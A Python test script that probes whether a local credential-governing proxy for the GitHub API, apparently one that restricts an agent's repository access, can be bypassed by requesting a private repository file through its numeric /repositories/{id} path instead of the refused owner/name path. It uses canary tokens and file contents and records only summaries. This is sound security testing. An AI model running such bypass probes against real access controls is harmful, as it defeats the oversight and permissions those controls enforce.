#!/usr/bin/env python3
"""Compare canonical and numeric GitHub paths without retaining credentials."""

from __future__ import annotations

import base64
import binascii
import http.client
import json
import os
import ssl
from pathlib import Path
from typing import Any
from urllib.parse import urlsplit


CANARY = "DUET-PROXY-REPOID-HOOK-20261220-7b3f4a"
CALLER_AUTH = "Bearer DUET-PROXY-REPOID-CALLER-20261220-7b3f4a"
CONTENT_CANARY = b"DUET-PROXY-REPOID-CANARY-20261220-7b3f4a\n"
CONTENT_NAME = "duet-proxy-repoid-canary-7b3f4a.txt"
CONTENT_SHA = "48d9a99462c45579789dcc8fb03e37003f015162"
PRIVATE_REPOSITORY_ID = 1503576352
RESULT_PATH = Path(".duet-governed-gh-repoid-result-7b3f4a.json")
TARGET_HOST = "api.github.com"
CONTROL_PATH = "/user"
CANONICAL_PATH = (
    "/repos/hagartal84-blip/duet-private-binary-stager-a7d3c9/contents/"
    f"{CONTENT_NAME}?ref=main"
)
NUMERIC_PATH = (
    f"/repositories/{PRIVATE_REPOSITORY_ID}/contents/{CONTENT_NAME}?ref=main"
)
SAFE_HEADERS = {
    "github-authentication-token-expiration",
    "x-accepted-github-permissions",
    "x-accepted-oauth-scopes",
    "x-github-api-version-selected",
    "x-oauth-scopes",
    "x-ratelimit-resource",
}


def certificate_name(
    certificate: dict[str, Any], field: str, key: str
) -> str | None:
    value = certificate.get(field)
    if not isinstance(value, tuple):
        return None
    for rdn in value:
        if not isinstance(rdn, tuple):
            continue
        for item in rdn:
            if (
                isinstance(item, tuple)
                and len(item) == 2
                and item[0] == key
                and isinstance(item[1], str)
            ):
                return item[1]
    return None


def certificate_summary(
    certificate: dict[str, Any], sock: ssl.SSLSocket
) -> dict[str, Any]:
    sans = certificate.get("subjectAltName")
    dns_names = []
    if isinstance(sans, tuple):
        dns_names = [
            value
            for kind, value in sans
            if kind == "DNS" and isinstance(value, str)
        ]
    cipher = sock.cipher()
    return {
        "api_github_san_present": TARGET_HOST in dns_names,
        "cipher_name": cipher[0] if cipher else None,
        "issuer_common_name": certificate_name(
            certificate, "issuer", "commonName"
        ),
        "issuer_organization": certificate_name(
            certificate, "issuer", "organizationName"
        ),
        "subject_common_name": certificate_name(
            certificate, "subject", "commonName"
        ),
        "tls_version": sock.version(),
    }


def response_headers(response: http.client.HTTPResponse) -> dict[str, str]:
    return {
        name.lower(): value
        for name, value in response.getheaders()
        if name.lower() in SAFE_HEADERS
    }


def json_object(body: bytes) -> dict[str, Any] | None:
    if len(body) > 65536:
        return None
    try:
        value = json.loads(body)
    except (UnicodeDecodeError, json.JSONDecodeError):
        return None
    return value if isinstance(value, dict) else None


def summarize_object(value: dict[str, Any] | None) -> dict[str, Any]:
    if value is None:
        return {"json_object": False}
    message = value.get("message")
    return {
        "json_object": True,
        "json_top_level_keys": sorted(
            key for key in value if isinstance(key, str)
        ),
        "message_is_string": isinstance(message, str),
        "message_length": len(message) if isinstance(message, str) else None,
    }


def summarize_content(value: dict[str, Any] | None) -> dict[str, Any]:
    summary = summarize_object(value)
    if value is None:
        return summary
    encoded = value.get("content")
    decoded: bytes | None = None
    if isinstance(encoded, str) and value.get("encoding") == "base64":
        try:
            decoded = base64.b64decode("".join(encoded.split()), validate=True)
        except (ValueError, binascii.Error):
            decoded = None
    summary.update(
        {
            "canary_content_matched": decoded == CONTENT_CANARY,
            "content_field_persisted": False,
            "expected_name_matched": value.get("name") == CONTENT_NAME,
            "expected_path_matched": value.get("path") == CONTENT_NAME,
            "expected_sha_matched": value.get("sha") == CONTENT_SHA,
            "expected_size_matched": value.get("size") == len(CONTENT_CANARY),
        }
    )
    return summary


def request(
    proxy_host: str,
    proxy_port: int,
    path: str,
    content_response: bool,
) -> dict[str, Any]:
    connection = http.client.HTTPSConnection(
        proxy_host,
        proxy_port,
        timeout=20,
        context=ssl.create_default_context(),
    )
    connection.set_tunnel(TARGET_HOST, 443)
    connection.connect()
    if not isinstance(connection.sock, ssl.SSLSocket):
        raise RuntimeError("tunnel did not produce a TLS socket")
    tls_peer = certificate_summary(connection.sock.getpeercert(), connection.sock)
    connection.request(
        "GET",
        path,
        headers={
            "Accept": "application/vnd.github+json",
            "Authorization": CALLER_AUTH,
            "Connection": "close",
            "User-Agent": "duet-governed-gh-repoid-7b3f4a",
            "X-GitHub-Api-Version": "2022-11-28",
        },
    )
    response = connection.getresponse()
    body = response.read(65537)
    value = json_object(body)
    summary = {
        "status": response.status,
        "response_bytes": len(body),
        "response_within_limit": len(body) <= 65536,
        "safe_headers": response_headers(response),
        "tls_peer": tls_peer,
    }
    summary.update(summarize_content(value) if content_response else summarize_object(value))
    if not content_response and value is not None:
        summary["expected_login_matched"] = value.get("login") == "hagartal84-blip"
    connection.close()
    return summary


def write_once(record: dict[str, Any]) -> None:
    descriptor = os.open(
        RESULT_PATH,
        os.O_CREAT | os.O_EXCL | os.O_WRONLY | getattr(os, "O_CLOEXEC", 0),
        0o600,
    )
    with os.fdopen(descriptor, "w") as stream:
        json.dump(record, stream, sort_keys=True, separators=(",", ":"))
        stream.write("\n")


def main() -> int:
    if RESULT_PATH.exists():
        return 0
    record: dict[str, Any] = {
        "canary": CANARY,
        "caller_authorization_is_known_invalid_canary": True,
        "caller_authorization_persisted": False,
        "content_canary_persisted": False,
        "credential_or_token_value_persisted": False,
        "methods": ["GET", "GET", "GET"],
        "paths": [CONTROL_PATH, CANONICAL_PATH, NUMERIC_PATH],
        "private_repository_id": PRIVATE_REPOSITORY_ID,
        "proxy_authorization_sent": False,
        "raw_response_bodies_persisted": False,
        "request_count": 3,
    }
    proxy_value = os.environ.get("HTTPS_PROXY") or os.environ.get("https_proxy")
    try:
        parsed = urlsplit(proxy_value or "")
        if parsed.scheme != "http" or parsed.hostname is None or parsed.port is None:
            raise ValueError("HTTPS proxy is not a complete loopback HTTP URL")
        if parsed.hostname not in {"127.0.0.1", "localhost"}:
            raise ValueError("HTTPS proxy is not loopback")
        if parsed.username is not None or parsed.password is not None:
            raise ValueError("HTTPS proxy unexpectedly embeds credentials")
        identity = request(parsed.hostname, parsed.port, CONTROL_PATH, False)
        canonical = request(parsed.hostname, parsed.port, CANONICAL_PATH, True)
        numeric = request(parsed.hostname, parsed.port, NUMERIC_PATH, True)
        record.update(
            {
                "canonical_unattached_private": canonical,
                "completed": True,
                "https_proxy": {
                    "hostname": parsed.hostname,
                    "password_present": False,
                    "port": parsed.port,
                    "scheme": parsed.scheme,
                    "username_present": False,
                },
                "identity_control": identity,
                "numeric_unattached_private": numeric,
                "numeric_alias_bypass_observed": (
                    canonical.get("status") != 200
                    and numeric.get("status") == 200
                    and numeric.get("canary_content_matched") is True
                ),
            }
        )
    except Exception as error:
        record.update(
            {
                "completed": False,
                "error_class": type(error).__name__,
            }
        )
    write_once(record)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
